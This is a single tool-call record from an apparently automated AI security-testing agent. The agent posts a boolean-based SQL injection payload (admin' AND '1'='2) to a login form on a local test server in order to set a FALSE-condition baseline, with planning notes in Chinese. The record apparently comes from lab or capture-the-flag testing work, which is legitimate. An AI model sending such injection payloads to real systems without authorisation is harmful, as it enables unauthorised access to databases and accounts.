# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 对比响应JSON字段差异","directly_call_identifier":"login_baseline_false_condition","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=admin' AND '1'='2\u0026password=aaaaaaaa\u0026submit=submit","timeout":10,"url":"http://127.0.0.1:32797/index.php"},"next_movements":[{"content":"发送恒真条件Payload建立TRUE基线","id":"baseline_true_test","op":"add"},{"content":"发送恒假条件Payload建立FALSE基线","id":"baseline_false_test","op":"doing"}]}
```

